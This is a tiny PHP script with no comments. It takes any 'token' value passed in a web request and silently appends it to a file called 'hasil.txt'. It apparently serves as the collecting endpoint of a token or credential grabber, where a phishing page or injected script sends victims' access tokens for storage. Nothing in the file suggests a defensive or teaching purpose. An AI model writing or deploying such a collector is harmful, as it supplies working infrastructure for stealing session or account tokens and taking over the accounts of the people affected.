<?php
if(isset($_GET['token'])){
    file_put_contents("hasil.txt", $_GET['token'].PHP_EOL, FILE_APPEND);
}
?>